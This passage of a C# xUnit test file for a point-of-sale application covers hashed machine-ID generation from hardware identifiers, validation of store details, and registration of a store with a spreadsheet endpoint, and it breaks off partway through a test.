using System.IO;
using System.Net;
using System.Net.Http;
using System.Text;
using System.Text.Json;
using System.Windows.Input;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using ShmeshPOS.Infrastructure;
using ShmeshPOS.Models;
using ShmeshPOS.Services;
using ShmeshPOS.ViewModels;
using Options = Microsoft.Extensions.Options.Options;

namespace ShmeshPOS.Tests;

// ---- Stand-ins shared by the registration tests ----------------------------------------------------

/// <summary>A computer whose machine ID is simply given.</summary>
internal sealed class FixedMachine(string id = FixedMachine.DefaultId, string basis = "WFBD") : IMachineIdentity
{
    public const string DefaultId = "3F9A-17C2-0B4D-99E1-A2C3-5D7F";
    public MachineId Get() => new(id, basis);
}

/// <summary>A computer that reports what each test tells it to.</summary>
internal sealed class FakeCriteria(MachineCriteria value) : IMachineCriteriaSource
{
    public MachineCriteria Value { get; set; } = value;
    public bool Fails { get; set; }
    public MachineCriteria Read() => Fails ? throw new InvalidOperationException("Windows would not say") : Value;
}

internal sealed class CountingApp : IApplicationControl
{
    public int Exits;
    public void ExitApplication() => Exits++;
    public void AllowClose(bool allow) { }
}

/// <summary>The registration service for the screens: saves and sends, or fails, as each test sets it up.</summary>
internal sealed class FakeStoreRegistration : IStoreRegistrationService
{
    public bool IsAvailable { get; set; } = true;
    public string MachineId { get; set; } = FixedMachine.DefaultId;
    public StoreInfo? Current { get; set; }
    public event EventHandler? Changed { add { } remove { } }

    public StoreInfo SuggestedDetails { get; set; } = StoreInfo.Empty;
    public RegistrationSend Outcome { get; set; } = RegistrationSend.Registered;
    public Exception? SaveFailure { get; set; }
    public Exception? SendFailure { get; set; }

    /// <summary>Set to make the save wait, like a slow connection, until the test lets it finish.</summary>
    public TaskCompletionSource? Gate { get; set; }

    public List<StoreInfo> Saved { get; } = [];
    public int Sends;

    public Task<StoreInfo?> RefreshAsync(CancellationToken cancellationToken = default) => Task.FromResult(Current);
    public Task<bool> NeedsRegistrationAsync(CancellationToken cancellationToken = default) => Task.FromResult(IsAvailable && Current is null);
    public StoreInfo Suggested() => SuggestedDetails;

    public async Task<StoreInfo> SaveAsync(StoreInfo details, CancellationToken cancellationToken = default)
    {
        if (Gate is not null) await Gate.Task;
        if (SaveFailure is not null) throw SaveFailure;
        Saved.Add(details);
        return Current = details.Tidy();
    }

    public Task<RegistrationSend> SendAsync(bool onlyWhenChanged = false, CancellationToken cancellationToken = default)
    {
        Sends++;
        return SendFailure is not null ? Task.FromException<RegistrationSend>(SendFailure) : Task.FromResult(Outcome);
    }

    public Task<RegistrationStatus> GetStatusAsync(CancellationToken cancellationToken = default) =>
        Task.FromResult(new RegistrationStatus(Current, null, false));
}

internal static class SampleStore
{
    public const string Address = "https://script.example/macros/s/abc/exec";
    public static readonly StoreInfo Details = new("Corner Canteen", "12 Main Street\nBrooklyn, NY 11211", "718-555-0100", "office@example.com", "Leah K");
}

// ---- The machine ID ---------------------------------------------------------------------------------

public class MachineIdentityTests : IDisposable
{
    private static readonly MachineCriteria Computer = new("7c1d5b0e-93a4-4f6b-8a51-2f0c9d3e4b77", "4C4C45440044351080344AC04F4D3233", "CN0PJ8F4WS20015B", "S4EVNX0M702451");
    private readonly string _folder = Path.Combine(Path.GetTempPath(), "shmeshpos-machine-" + Guid.NewGuid().ToString("N"));

    private string StateFile => Path.Combine(_folder, "machine-id.json");

    public void Dispose()
    {
        if (Directory.Exists(_folder)) Directory.Delete(_folder, recursive: true);
    }

    private MachineId Id(MachineCriteria criteria, string? file = null) =>
        new MachineIdentity(new FakeCriteria(criteria), file ?? StateFile, NullLogger<MachineIdentity>.Instance).Get();

    [Fact]
    public void The_id_is_a_short_code_made_from_the_computer_and_says_nothing_about_it()
    {
        var id = Id(Computer);

        Assert.Matches("^[0-9A-F]{4}(-[0-9A-F]{4}){5}$", id.Value);
        Assert.Equal("WFBD", id.Basis); // all four criteria were there

        // What is kept on the computer holds fingerprints, never a serial number.
        var kept = File.ReadAllText(StateFile);
        Assert.Contains(id.Value, kept);
        Assert.All(new[] { Computer.Windows, Computer.Firmware, Computer.Board, Computer.Disk },
            value => Assert.DoesNotContain(value, kept, StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void The_same_computer_gets_the_same_id_even_after_the_POS_is_removed_and_installed_again()
    {
        var first = Id(Computer);
        Assert.Equal(first, Id(Computer)); // the POS was started again

        // Removed with its data folder and installed again: the ID is worked out from the computer, not remembered.
        Directory.Delete(_folder, recursive: true);
        Assert.Equal(first, Id(Computer));

        // How the values are written does not matter: Windows gives the same ones in another case, or with spaces.
        Directory.Delete(_folder, recursive: true);
        Assert.Equal(first, Id(Computer with { Windows = Computer.Windows.ToUpperInvariant(), Disk = "  " + Computer.Disk.ToLowerInvariant() + " " }));
    }

    [Fact]
    public void Another_computer_gets_another_id()
    {
        var first = Id(Computer);
        var elsewhere = Path.Combine(_folder, "other", "machine-id.json");

        Assert.NotEqual(first.Value, Id(Computer with { Windows = "0b9e2d44-5a17-4c08-9f3e-6d21a7c8e915" }, elsewhere).Value);
    }

    [Fact]
    public void One_replaced_part_or_one_value_that_cannot_be_read_does_not_change_the_id()
    {
        var first = Id(Computer);

        Assert.Equal(first, Id(Computer with { Disk = "WD-WX41A49H2137" }));   // the disk was replaced
        Assert.Equal(first, Id(Computer with { Disk = "WD-WX41A49H2137" }));   // and stays replaced
        Assert.Equal(first, Id(Computer with { Disk = "" }));                  // Windows would not say today
        Assert.Equal(first, Id(Computer with { Disk = "WD-WX41A49H2137", Board = "To be filled by O.E.M." })); // nor the board
    }

    [Fact]
    public void A_new_motherboard_is_one_replaced_part_although_two_of_the_criteria_are_kept_on_it()
    {
        var first = Id(Computer);
        var newBoard = Computer with { Firmware = "11112222333344445555666677778888", Board = "PF2XK9QT" };

        Assert.Equal(first, Id(newBoard));
        // The computer is measured from what it is now: a new disk some time later is again one part.
        Assert.Equal(first, Id(newBoard with { Disk = "WD-WX41A49H2137" }));
    }

    [Fact]
    public void Two_parts_replaced_at_once_is_another_computer()
    {
        var first = Id(Computer);

        // A new Windows on a new disk; and, from there, a new motherboard with a new disk.
        var second = Id(Computer with { Windows = "0b9e2d44-5a17-4c08-9f3e-6d21a7c8e915", Disk = "WD-WX41A49H2137" });
        Assert.NotEqual(first.Value, second.Value);
        var third = Id(Computer with { Windows = "0b9e2d44-5a17-4c08-9f3e-6d21a7c8e915", Firmware = "11112222333344445555666677778888", Disk = "S5GXNF0R911204" });
        Assert.NotEqual(second.Value, third.Value);
    }

    [Fact]
    public void A_computer_that_gives_only_two_criteria_keeps_its_id_through_one_replaced_part_too()
    {
        // A cheap register: the maker never filled in the board's serial number or the firmware identifier.
        var register = Computer with { Firmware = "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF", Board = "Default string" };
        var first = Id(register);
        Assert.Equal("WD", first.Basis);

        Assert.Equal(first, Id(register with { Disk = "" }));                  // Windows would not say today
        Assert.Equal(first, Id(register with { Disk = "WD-WX41A49H2137" }));   // the disk was replaced
        Assert.Equal(first, Id(register with { Disk = "WD-WX41A49H2137" }));

        // Both of them changed: nothing is left that says it is the same computer.
        Assert.NotEqual(first.Value, Id(register with { Windows = "0b9e2d44-5a17-4c08-9f3e-6d21a7c8e915", Disk = "S5GXNF0R911204" }).Value);
    }

    [Fact]
    public void A_start_on_which_nothing_can_be_read_does_not_cost_the_computer_its_id()
    {
        var first = Id(Computer);

        Assert.Equal(first, Id(new MachineCriteria("", "", "", "")));
        Assert.Equal(first, new MachineIdentity(new FakeCriteria(Computer) { Fails = true }, StateFile, NullLogger<MachineIdentity>.Instance).Get());
        // And the day after it is still measured against the computer itself: a copy elsewhere is not it.
        Assert.Equal(first, Id(Computer));
        var other = new MachineCriteria("0b9e2d44-5a17-4c08-9f3e-6d21a7c8e915", "11112222333344445555666677778888", "PF2XK9QT", "S5GXNF0R911204");
        Assert.NotEqual(first.Value, Id(other).Value);
    }

    [Fact]
    public void A_copy_of_the_POS_folder_on_another_computer_does_not_carry_the_id_along()
    {
        var first = Id(Computer);

        // The file came along (a disk image, a copied ProgramData folder), but nothing else is the same computer.
        var other = new MachineCriteria("0b9e2d44-5a17-4c08-9f3e-6d21a7c8e915", "11112222333344445555666677778888", "PF2XK9QT", "S4EVNX0M702451");
        var copied = Id(other);
        Assert.NotEqual(first.Value, copied.Value);
        Assert.Equal(copied, Id(other)); // and that one is now this computer's
    }

    [Fact]
    public void A_computer_that_gives_nothing_gets_a_made_up_id_that_it_keeps()
    {
        var nothing = new MachineCriteria("", "00000000000000000000000000000000", "Default string", "   ");

        var first = Id(nothing);
        Assert.Matches("^[0-9A-F]{4}(-[0-9A-F]{4}){5}$", first.Value);
        Assert.Equal("R", first.Basis);
        Assert.Equal(first, Id(nothing)); // kept in its file

        // Two such computers do not get the same ID.
        Assert.NotEqual(first.Value, Id(nothing, Path.Combine(_folder, "other", "machine-id.json")).Value);

        // Reading the computer fails altogether: still an ID, and the POS starts.
        var failing = new MachineIdentity(new FakeCriteria(Computer) { Fails = true }, Path.Combine(_folder, "failing", "machine-id.json"), NullLogger<MachineIdentity>.Instance);
        Assert.Equal("R", failing.Get().Basis);
    }

    [Fact]
    public void A_damaged_or_unwritable_file_does_not_stop_the_POS()
    {
        var first = Id(Computer);
        File.WriteAllText(StateFile, "{ not json");
        Assert.Equal(first, Id(Computer)); // worked out again, the same

        // The file cannot be written at all (its "folder" is a file): the ID is still the computer's.
        var blocked = Path.Combine(_folder, "blocked");
        File.WriteAllText(blocked, "x");
        Assert.Equal(first, Id(Computer, Path.Combine(blocked, "machine-id.json")));

        // What another Windows account left half-written is not in the way of this one ...
        Directory.CreateDirectory(StateFile + ".partial");
        File.Delete(StateFile);
        Assert.Equal(first, Id(Computer));
        Assert.True(File.Exists(StateFile));

        // ... and a file that cannot be replaced (here: a folder of that name) leaves nothing of ours behind.
        var taken = Path.Combine(_folder, "taken", "machine-id.json");
        Directory.CreateDirectory(taken);
        Assert.Equal(first, Id(Computer, taken));
        Assert.Equal([taken], Directory.GetFileSystemEntries(Path.GetDirectoryName(taken)!));
    }

    [Theory]
    [InlineData("To be filled by O.E.M.")]
    [InlineData("Default string")]
    [InlineData("None")]
    [InlineData("00000000-0000-0000-0000-000000000000x", false)]
    [InlineData("FFFFFFFFFFFFFFFF")]
    [InlineData("0000000000000000")]
    [InlineData("   ")]
    [InlineData("123")]
    [InlineData("System Serial Number")]
    public void What_a_maker_left_unfilled_is_not_a_criterion(string value, bool ignored = true) =>
        Assert.Equal(ignored, MachineIdentity.Clean(value).Length == 0);

    [Fact]
    public void The_firmware_identifier_and_the_board_serial_are_found_in_the_SMBIOS_tables()
    {
        var uuid = Convert.FromHexString("4C4C45440044351080344AC04F4D3233");
        var tables = new List<byte>();
        void Structure(byte type, byte[] formatted, params string[] texts)
        {
            tables.Add(type);
            tables.Add((byte)(formatted.Length + 4));
            tables.AddRange([0, 0]); // handle
            tables.AddRange(formatted);
            foreach (var text in texts) { tables.AddRange(Encoding.ASCII.GetBytes(text)); tables.Add(0); }
            if (texts.Length == 0) tables.Add(0);
            tables.Add(0);
        }
        Structure(0, new byte[14], "Maker BIOS", "1.2.3");
        Structure(1, [1, 2, 0, 3, .. uuid, 6, 0, 0], "Maker", "Model 5", "SYS-SERIAL");
        Structure(2, [1, 2, 0, 3, 0, 0, 0, 0, 0, 0, 0], "Maker", "Board 7", " BRD-7788 ");
        Structure(127, []);
        byte[] raw = [0, 3, 0, 0, .. BitConverter.GetBytes(tables.Count), .. tables];

        Assert.Equal(("4C4C45440044351080344AC04F4D3233", "BRD-7788"), Smbios.Read(raw));

        // Cut short or empty, it gives nothing and does not fail.
        Assert.Equal(("", ""), Smbios.Read([]));
        Assert.Equal(("", ""), Smbios.Read(raw.AsSpan(0, 12)));
        _ = Smbios.Read(raw.AsSpan(0, raw.Length - 9));
    }

    [Fact]
    public void This_computer_can_be_read_without_administrator_rights()
    {
        var criteria = new WindowsMachineCriteria(NullLogger<WindowsMachineCriteria>.Instance).Read();

        // Every Windows has its own identifier; the others depend on the hardware (a virtual machine may give none).
        Assert.NotEqual("", MachineIdentity.Clean(criteria.Windows));
        var id = new MachineIdentity(new FakeCriteria(criteria), StateFile, NullLogger<MachineIdentity>.Instance).Get();
        Assert.Contains("W", id.Basis);
        Assert.Equal(id, Id(new WindowsMachineCriteria(NullLogger<WindowsMachineCriteria>.Instance).Read())); // read twice, the same
    }
}

// ---- The store's details ----------------------------------------------------------------------------

public class StoreDetailsTests
{
    [Fact]
    public void Details_are_tidied_and_everything_is_needed()
    {
        var typed = new StoreInfo("  Corner   Canteen ", " 12 Main Street \r\n\r\n  Brooklyn, NY 11211\r\n", " 718-555-0100 ", " office@example.com ", " Leah K ");
        var tidy = typed.Tidy();

        Assert.Equal("12 Main Street\nBrooklyn, NY 11211", tidy.Address);
        Assert.Equal(["12 Main Street", "Brooklyn, NY 11211"], tidy.AddressLines);
        Assert.Equal("12 Main Street, Brooklyn, NY 11211", tidy.AddressOnOneLine);
        Assert.Equal(("718-555-0100", "office@example.com", "Leah K"), (tidy.Phone, tidy.Email, tidy.Contact));
        Assert.Empty(typed.Missing());

        Assert.Equal(5, StoreInfo.Empty.Missing().Count);
        Assert.Contains("the store's own name", (SampleStore.Details with { Name = "shmesh pos" }).Missing()); // the name the POS came with is nobody's
        Assert.Contains("a real phone number", Assert.Single((SampleStore.Details with { Phone = "1212121212" }).Missing()));
        Assert.Contains("a complete phone number", Assert.Single((SampleStore.Details with { Phone = "555-0100" }).Missing()));
        Assert.Contains("an e-mail address like", Assert.Single((SampleStore.Details with { Email = "office at example" }).Missing()));
        Assert.Contains("at most 3 lines", Assert.Single((SampleStore.Details with { Address = "a\nb\nc\nd" }).Missing()));
        Assert.Contains("at most 200 characters", Assert.Single((SampleStore.Details with { Address = new string('x', 90) + "\n" + new string('y', 90) + "\n" + new string('z', 30) }).Missing()));
        Assert.Contains("at most 100 characters each", Assert.Single((SampleStore.Details with { Address = new string('x', 120) }).Missing()));
        Assert.Contains("the name of the person", Assert.Single((SampleStore.Details with { Contact = " " }).Missing()));
        Assert.Empty((SampleStore.Details with { Phone = "+44 20 7946 0958" }).Missing()); // a store outside North America
    }

    [Fact]
    public void The_store_belongs_to_the_computer_on_record_and_without_a_record_to_the_one_the_sheet_confirmed()
    {
        const string me = FixedMachine.DefaultId, other = "A1B2-C3D4-E5F6-0718-293A-4B5C";

        Assert.True(StoreKeys.IsRegistrar(me.ToLowerInvariant(), [], me));
        Assert.False(StoreKeys.IsRegistrar(other, [StoreKeys.Sent(me)], me));
        // A store that version 0.5.3 registered has no record: the sheet's confirmation says which computer it was.
        Assert.True(StoreKeys.IsRegistrar(null, [StoreKeys.Sent(me)], me));
        Assert.False(StoreKeys.IsRegistrar(null, [StoreKeys.Sent(other)], me));
        // Nobody's yet: the first to send.
        Assert.True(StoreKeys.IsRegistrar(null, [], me));
        Assert.True(StoreKeys.IsRegistrar("", [], me));
    }
}

// ---- Registering: the database and the sheet --------------------------------------------------------

[Collection(PostgresTestBase.CollectionName)]
public class StoreRegistrationTests : PostgresTestBase
{
    private readonly ShiftedClock _clock = new();
    private static readonly string Registered = """{"ok":true,"registered":true,"known":false}""";

    private static SessionService Nobody => new();

    private static SessionService Cashier()
    {
        var session = new SessionService();
        session.SignIn(new User { Id = 99, Username = "sara", DisplayName = "Sara", PinHash = "x", Role = UserRole.Cashier });
        return session;
    }

    private const string RegisterMachine = "0E11-22F3-4A5B-6C7D-8E9F-A0B1";
    private const string OtherMachine = "A1B2-C3D4-E5F6-0718-293A-4B5C";

    /// <summary>
    /// The POS on one computer of the store: its main computer, or with <paramref name="server"/> false another
    /// register. <paramref name="role"/> is what Registration:Server says in that computer's settings file.
    /// </summary>
    private StoreRegistrationService Service(HttpMessageHandler web, bool server = true, string url = SampleStore.Address, ISessionService? session = null,
        IOptions<PosOptions>? pos = null, IMachineIdentity? machine = null, bool? role = null) =>
        new(new HttpClient(web), DbFactory, session ?? Session, machine ?? (server ? new FixedMachine() : new FixedMachine(RegisterMachine, "WD")),
            pos ?? Options.Create(new PosOptions { TerminalName = "FRONT-1" }), Options.Create(new RegistrationOptions { Url = url, Server = role }), _clock,
            NullLogger<StoreRegistrationService>.Instance);

    private async Task<string?> RegistrarAsync()
    {
        await using var db = DbFactory.CreateDbContext();
        return await db.StoreSettings.AsNoTracking().Where(s => s.Key == StoreKeys.Registrar).Select(s => s.Value).FirstOrDefaultAsync();
    }

    private static Dictionary<string, string> Body((HttpMethod Method, Uri Address, string Body) request) =>
        JsonSerializer.Deserialize<Dictionary<string, string>>(request.Body)!;

    [PostgresFact]
    public async Task The_first_computer_asks_once_and_then_every_register_uses_what_was_registered()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer(Registered));
        var pos = Options.Create(new PosOptions { StoreName = "Hilltop Grocery", TerminalName = "SERVER" });
        var server = Service(web, session: Nobody, pos: pos);
        var changes = 0;
        server.Changed += (_, _) => changes++;

        // A store without details is asked for them, on whichever of its computers starts: unless registration
        // is off there, or that computer was told to leave it to the others.
        Assert.True(server.IsAvailable);
        Assert.True(await server.NeedsRegistrationAsync());
        Assert.True(await Service(web, server: false, session: Nobody).NeedsRegistrationAsync());
        Assert.False(await Service(web, server: false, session: Nobody, role: false).NeedsRegistrationAsync());
        var off = Service(web, url: "", session: Nobody);
        Assert.False(off.IsAvailable);
        Assert.False(await off.NeedsRegistrationAsync());
        Assert.False(Service(web, url: "http://script.example/exec").IsAvailable); // never over plain http

        // The name given to the installer is offered; the name the POS came with is not.
        Assert.Equal(StoreInfo.Empty with { Name = "Hilltop Grocery" }, server.Suggested());
        Assert.Equal(StoreInfo.Empty, Service(web, pos: Options.Create(new PosOptions())).Suggested());
        Assert.Null(await server.RefreshAsync());
        Assert.Equal("Hilltop Grocery", pos.Value.StoreName); // nothing registered: the settings file's name stays

        // Nothing is saved until everything is there, and never from a computer that was told to stay out of it.
        var incomplete = await Assert.ThrowsAsync<PosException>(() => server.SaveAsync(SampleStore.Details with { Phone = "", Contact = "" }));
        Assert.Contains("the store's phone number; the name of the person to contact", incomplete.Message);
        await Assert.ThrowsAsync<PosException>(() => Service(web, server: false, session: Nobody, role: false).SaveAsync(SampleStore.Details));
        Assert.True(await server.NeedsRegistrationAsync());

        // It is saved before anyone has logged in: that is how a new store starts.
        var saved = await server.SaveAsync(SampleStore.Details with { Name = "  Corner Canteen  " });
        Assert.Equal(SampleStore.Details, saved);
        Assert.Equal(SampleStore.Details, server.Current);
        Assert.Equal(1, changes);
        Assert.Equal("Corner Canteen", pos.Value.StoreName); // what every screen and report shows from here on
        Assert.False(await server.NeedsRegistrationAsync());
        Assert.False(await Service(web, server: false, session: Nobody).NeedsRegistrationAsync()); // the database has them: nobody is asked again
        Assert.Empty(web.Requests); // saving sends nothing by itself

        // After that it is a setting like any other: not without logging in, not for a cashier.
        var changed = SampleStore.Details with { Name = "Corner Canteen & Bakery", Contact = "Miriam S" };
        await Assert.ThrowsAsync<PosException>(() => server.SaveAsync(changed));
        await Assert.ThrowsAsync<PosException>(() => Service(web, session: Cashier()).SaveAsync(changed));
        Assert.Equal(SampleStore.Details, await server.RefreshAsync());

        // An administrator changes it, on any register; the other registers pick it up.
        var officePos = Options.Create(new PosOptions { TerminalName = "OFFICE" });
        var office = Service(web, server: false, pos: officePos);
        Assert.Equal(changed, await office.SaveAsync(changed));
        Assert.Equal("Corner Canteen & Bakery", officePos.Value.StoreName);
        Assert.Equal("Corner Canteen", pos.Value.StoreName);
        Assert.Equal(changed, await server.RefreshAsync());
        Assert.Equal("Corner Canteen & Bakery", pos.Value.StoreName);
        Assert.Equal(2, changes);
        await server.RefreshAsync();
        Assert.Equal(2, changes); // nothing changed, nothing announced

        await using var db = DbFactory.CreateDbContext();
        var kept = await db.StoreSettings.AsNoTracking().Where(s => s.Key.StartsWith("store.")).ToDictionaryAsync(s => s.Key, s => s.Value);
        Assert.Equal(["store.address", "store.contact", "store.email", "store.name", "store.phone", "store.registered_at"], kept.Keys.Order());
        Assert.Equal("12 Main Street\nBrooklyn, NY 11211", kept["store.address"]);
    }

    [PostgresFact]
    public async Task The_registration_goes_out_with_the_machine_id_and_again_only_when_something_changed()
    {
        var answers = new Queue<string>([Registered, """{"ok":true,"registered":true,"known":true}""", """{"ok":true,"registered":true,"known":true}"""]);
        var web = new FakeWeb(_ => FakeWeb.Answer(answers.Dequeue()));
        var server = Service(web);

        Assert.Equal(RegistrationSend.NothingToSend, await server.SendAsync()); // no store yet
        await server.SaveAsync(SampleStore.Details);
        Assert.Equal(new RegistrationStatus(SampleStore.Details, null, false), await server.GetStatusAsync());

        Assert.Equal(RegistrationSend.Registered, await server.SendAsync());

        var (method, address, body) = Assert.Single(web.Requests);
        Assert.Equal(HttpMethod.Post, method);
        Assert.Equal(SampleStore.Address, address.ToString());
        var sent = JsonSerializer.Deserialize<Dictionary<string, string>>(body)!;
        // No "id": a sheet whose script only knows feedback refuses this instead of writing it as feedback.
        Assert.Equal(["address", "app", "basis", "computer", "contact", "email", "machine", "phone", "register", "store", "type", "version", "windows"], sent.Keys.Order());
        Assert.Equal(("ShmeshPOS", "registration", FixedMachine.DefaultId, "WFBD"), (sent["app"], sent["type"], sent["machine"], sent["basis"]));
        Assert.Equal(("Corner Canteen", "12 Main Street, Brooklyn, NY 11211", "718-555-0100", "office@example.com", "Leah K"),
            (sent["store"], sent["address"], sent["phone"], sent["email"], sent["contact"]));
        Assert.Equal((Environment.MachineName, "FRONT-1"), (sent["computer"], sent["register"]));
        Assert.Equal(typeof(StoreRegistrationService).Assembly.GetName().Version!.ToString(3), sent["version"]);
        Assert.Contains("Windows", sent["windows"]);

        var status = await server.GetStatusAsync();
        Assert.True(status.UpToDate);
        Assert.InRange(status.ConfirmedUtc!.Value, DateTime.UtcNow.AddMinutes(-2), DateTime.UtcNow.AddMinutes(2));

        // The sheet has it: nothing more goes out while nothing changes, however often the POS looks.
        Assert.Equal(RegistrationSend.NothingToSend, await server.SendAsync(onlyWhenChanged: true));
        Assert.Equal(RegistrationSend.NothingToSend, await Service(web).SendAsync(onlyWhenChanged: true)); // nor after a restart
        Assert.Single(web.Requests);

        // Once after every start the POS says that it is there; the sheet knows the machine.
        Assert.Equal(RegistrationSend.AlreadyRegistered, await server.SendAsync());
        Assert.Equal(2, web.Requests.Count);

        // The database remembers which computer registered the store; another register sees that it is registered.
        Assert.Equal(FixedMachine.DefaultId, await RegistrarAsync());
        var elsewhere = await Service(web, server: false).GetStatusAsync();
        Assert.Equal((false, false, (await server.GetStatusAsync()).ConfirmedUtc), (elsewhere.SentFromHere, elsewhere.UpToDate, elsewhere.ConfirmedUtc));
        Assert.NotNull(elsewhere.ConfirmedUtc);

        // The details were changed on another register: the computer that registered notices and sends them.
        await Service(web, server: false).SaveAsync(SampleStore.Details with { Phone = "718-555-0199" });
        Assert.False((await server.GetStatusAsync()).UpToDate);
        Assert.Equal(RegistrationSend.AlreadyRegistered, await server.SendAsync(onlyWhenChanged: true));
        Assert.Equal("718-555-0199", Body(web.Requests[^1])["phone"]);
        Assert.Equal(FixedMachine.DefaultId, Body(web.Requests[^1])["machine"]);
        Assert.True((await server.GetStatusAsync()).UpToDate);

        // The store's other computers never send, and neither does a computer where registration is off.
        Assert.Equal(RegistrationSend.NothingToSend, await Service(web, server: false).SendAsync());
        Assert.Equal(RegistrationSend.NothingToSend, await Service(web, url: "").SendAsync());
        Assert.Equal(3, web.Requests.Count);
        Assert.Equal(FixedMachine.DefaultId, await RegistrarAsync());
    }

    [PostgresFact]
    public async Task A_store_is_registered_once_by_whichever_computer_is_first_and_the_database_remembers_which()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer(Registered));
        // A store whose database is on a computer without the POS: every computer is "a register".
        var front = Service(web, server: false, session: Nobody);
        var back = Service(web, session: Nobody, machine: new FixedMachine(OtherMachine, "WD"));
        Assert.True(await front.NeedsRegistrationAsync());
        Assert.True(await back.NeedsRegistrationAsync());

        await front.SaveAsync(SampleStore.Details);
        Assert.Null(await RegistrarAsync()); // nobody's until it is sent from somewhere
        Assert.Equal(RegistrationSend.Registered, await front.SendAsync());
        Assert.Equal(RegisterMachine, await RegistrarAsync());

        // The second computer is not asked, sends nothing, and cannot make the store its own.
        Assert.False(await back.NeedsRegistrationAsync());
        Assert.Equal(SampleStore.Details, back.Current);
        Assert.Equal(RegistrationSend.NothingToSend, await back.SendAsync());
        Assert.Equal(RegistrationSend.NothingToSend, await back.SendAsync(onlyWhenChanged: true));
        Assert.Equal(RegisterMachine, await RegistrarAsync());
        Assert.Equal(RegisterMachine, Body(Assert.Single(web.Requests))["machine"]);
        Assert.False((await back.GetStatusAsync()).SentFromHere);
        Assert.True((await front.GetStatusAsync()).SentFromHere);

        // A computer that was told to stay out of it does nothing even in a store that is nobody's yet.
        await using (var db = DbFactory.CreateDbContext())
        {
            db.StoreSettings.RemoveRange(await db.StoreSettings.Where(s => s.Key.StartsWith("registration.")).ToListAsync());
            await db.SaveChangesAsync();
        }
        var quiet = Service(web, session: Nobody, machine: new FixedMachine(OtherMachine, "WD"), role: false);
        Assert.Equal(RegistrationSend.NothingToSend, await quiet.SendAsync());
        Assert.False((await quiet.GetStatusAsync()).SentFromHere);
        Assert.Null(await RegistrarAsync());

        // Details that were saved but never sent from anywhere (in Settings, say): the first computer to send has the store.
        Assert.Equal(RegistrationSend.Registered, await back.SendAsync(onlyWhenChanged: true));
        Assert.Equal(OtherMachine, await RegistrarAsync());
        Assert.Equal(RegistrationSend.NothingToSend, await front.SendAsync());

        // The registering computer was replaced: Registration:Server = true on the new one takes the store over.
        var replacement = Service(web, server: false, session: Nobody, role: true);
        Assert.Equal(RegistrationSend.Registered, await replacement.SendAsync(onlyWhenChanged: true));
        Assert.Equal(RegisterMachine, await RegistrarAsync());
        Assert.Equal(RegistrationSend.NothingToSend, await back.SendAsync());
    }

    [PostgresFact]
    public async Task A_store_that_version_0_5_3_registered_stays_with_the_computer_the_sheet_confirmed()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer(Registered));
        var server = Service(web);
        await server.SaveAsync(SampleStore.Details);
        Assert.Equal(RegistrationSend.Registered, await server.SendAsync());
        // As 0.5.3 left it: the details and the sheet's confirmation, and no record of which computer registered.
        await using (var db = DbFactory.CreateDbContext())
        {
            db.StoreSettings.Remove(await db.StoreSettings.SingleAsync(s => s.Key == StoreKeys.Registrar));
            await db.SaveChangesAsync();
        }

        // A register that is updated first neither asks nor takes the store.
        var register = Service(web, server: false, session: Nobody);
        Assert.False(await register.NeedsRegistrationAsync());
        Assert.Equal(RegistrationSend.NothingToSend, await register.SendAsync());
        Assert.False((await register.GetStatusAsync()).SentFromHere);
        Assert.Null(await RegistrarAsync());

        // The computer that registered it is put on record when it starts, without sending what the sheet has.
        Assert.True((await server.GetStatusAsync()).SentFromHere);
        Assert.Equal(RegistrationSend.NothingToSend, await Service(web).SendAsync(onlyWhenChanged: true));
        Assert.Equal(FixedMachine.DefaultId, await RegistrarAsync());
        Assert.Single(web.Requests);
    }

    [PostgresFact]
    public async Task Only_the_registration_sheets_own_answer_counts_and_until_then_it_is_tried_again()
    {
        var answers = new Queue<Func<HttpResponseMessage>>([
            () => throw new HttpRequestException("No such host is known."),
            () => FakeWeb.Answer("<html><body>Sign in to continue</body></html>"),
            () => FakeWeb.Answer("Service unavailable", HttpStatusCode.ServiceUnavailable),
            () => throw new TaskCanceledException("The request timed out."),
            // The sheet's script is still the one from before registrations: it refuses, and writes nothing.
            () => FakeWeb.Answer("""{"ok":false,"retry":false,"error":"the feedback has no id"}"""),
            () => FakeWeb.Answer("""{"ok":false,"retry":true,"error":"the limit for one day has been reached"}"""),
            // An answer meant for feedback is not a registration either.
            () => FakeWeb.Answer("""{"ok":true}"""),
            () => FakeWeb.Answer("""{"ok":true,"registered":"yes"}"""),
            () => FakeWeb.Answer(Registered),
        ]);
        var web = new FakeWeb(_ => answers.Dequeue()());
        var server = Service(web);
        await server.SaveAsync(SampleStore.Details);

        for (var attempt = 0; attempt < 8; attempt++)
        {
            Assert.Equal(RegistrationSend.Waiting, await server.SendAsync(onlyWhenChanged: true));
            Assert.Null((await server.GetStatusAsync()).ConfirmedUtc);
        }
        Assert.Equal(RegistrationSend.Registered, await server.SendAsync(onlyWhenChanged: true));
        Assert.NotNull((await server.GetStatusAsync()).ConfirmedUtc);
        Assert.Equal(9, web.Requests.Count);
        Assert.Single(web.Requests.Select(r => Body(r)["machine"]).Distinct());
    }

    [PostgresFact]
    public async Task The_sheet_adds_a_machine_it_does_not_know_and_updates_one_it_knows()
    {
        var sheet = new FakeGoogleSheet();
        var server = Service(sheet.AsWeb());
        await server.SaveAsync(SampleStore.Details);

        Assert.Equal(RegistrationSend.Registered, await server.SendAsync());

        var rows = sheet.Registrations;
        Assert.Equal(2, rows.Length);
        Assert.Equal(["First registered", "Last seen", "Machine ID", "Store", "Address", "Phone", "E-mail", "Contact", "Computer", "Register", "Version", "Windows",
            "Made from", "Times seen"], rows[0]);
        var first = rows[1];
        Assert.InRange(DateTime.Parse(first[0]).ToUniversalTime(), DateTime.UtcNow.AddMinutes(-2), DateTime.UtcNow.AddMinutes(2));
        Assert.Equal([FixedMachine.DefaultId, "Corner Canteen", "12 Main Street, Brooklyn, NY 11211", "718-555-0100", "office@example.com", "Leah K",
            Environment.MachineName, "FRONT-1", typeof(StoreRegistrationService).Assembly.GetName().Version!.ToString(3)], first[2..11]);
        Assert.Equal(("WFBD", "1"), (first[12], first[13]));

        // The same machine again: the sheet compares the machine ID, finds it, and keeps one row.
        Assert.Equal(RegistrationSend.AlreadyRegistered, await server.SendAsync());
